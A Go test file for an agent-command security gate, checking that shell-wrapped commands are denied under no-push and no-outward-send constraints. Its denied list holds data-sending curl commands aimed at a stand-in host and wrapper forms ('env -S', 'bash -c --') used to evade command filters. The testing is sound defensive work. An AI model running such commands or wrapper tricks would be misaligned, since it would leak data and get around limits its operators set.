package taskboundary_test

import (
	"os"
	"path/filepath"
	"testing"

	"github.com/nwverse/persona/server/internal/node/secgate/taskboundary"
	"github.com/nwverse/persona/server/internal/proto"
)

func TestEvaluateShellWrapperOptionsBeforeAndAfterDashC(t *testing.T) {
	home := t.TempDir()
	cwd := filepath.Join(home, "repo")
	if err := os.MkdirAll(cwd, 0o755); err != nil {
		t.Fatal(err)
	}

	pushBC := &proto.BoundaryConstraints{NoGitPushMerge: true}
	pushDenied := []string{
		"bash -o pipefail -c 'git push origin main'",
		"bash -euo pipefail -c 'git push origin main'",
		"sh -o errexit -c 'git merge feature'",
		"bash +e -c 'git push origin main'",
		"bash +o errexit -c 'git push origin main'",
		"bash -O extglob -c 'git push origin main'",
		"bash --rcfile /dev/null -c 'git push origin main'",
		"bash --init-file /dev/null -c 'git push origin main'",
		"bash -c -- 'git push origin main'",
		"sh -c -- 'git merge feature'",
		"bash -c -e 'git push origin main'",
		"bash -co pipefail 'git push origin main'",
		"env -iS 'git push origin main'",
		"env -S'git push origin main'",
		"env -iS'git merge feature'",
		"env -iu FOO -S 'git push origin main'",
	}
	for _, cmd := range pushDenied {
		dec := taskboundary.Evaluate(pushBC, home, cwd, cwd, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil)
		if !dec.Denied() || dec.Code() != "no_git_push_merge" {
			t.Fatalf("NoGitPushMerge Bash(%q): got denied=%v code=%q, want denied/no_git_push_merge", cmd, dec.Denied(), dec.Code())
		}
	}

	outwardBC := &proto.BoundaryConstraints{NoOutwardSend: true}
	outwardDenied := []string{
		"bash -euo pipefail -c 'curl -X POST https://example.test/hook -d hi'",
		"sh -o errexit -c 'curl -d secret https://example.test/hook'",
		"bash +e -c 'gh pr create --title x --body y'",
		"bash -c -- 'curl -X POST https://example.test/hook -d hi'",
		"sh -c -e 'curl -X POST https://example.test/hook -d hi'",
		"env -iS 'curl -X POST https://example.test/hook -d hi'",
		"env -S'curl -d hi https://example.test/hook'",
	}
	for _, cmd := range outwardDenied {
		dec := taskboundary.Evaluate(outwardBC, home, cwd, cwd, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil)
		if !dec.Denied() || dec.Code() != "no_outward_send" {
			t.Fatalf("NoOutwardSend Bash(%q): got denied=%v code=%q, want denied/no_outward_send", cmd, dec.Denied(), dec.Code())
		}
	}

	// Safe read-only wrapped commands must continue to pass both constraints.
	safe := []string{
		"bash -euo pipefail -c 'git status'",
		"sh -o errexit -c 'git diff HEAD'",
		"bash +e -c 'git log -n 5'",
		"bash -c -- 'git status'",
		"bash -c -e 'git status'",
		"bash -co pipefail 'git status'",
		"env -iS 'git status'",
		"env -S'git status'",
		"env -uAWS_SECRET git status",
	}
	for _, cmd := range safe {
		if dec := taskboundary.Evaluate(pushBC, home, cwd, cwd, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil); dec.Denied() {
			t.Fatalf("safe NoGitPushMerge Bash(%q) unexpectedly denied: %s", cmd, dec.Reason())
		}
		if dec := taskboundary.Evaluate(outwardBC, home, cwd, cwd, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil); dec.Denied() {
			t.Fatalf("safe NoOutwardSend Bash(%q) unexpectedly denied: %s", cmd, dec.Reason())
		}
	}
}
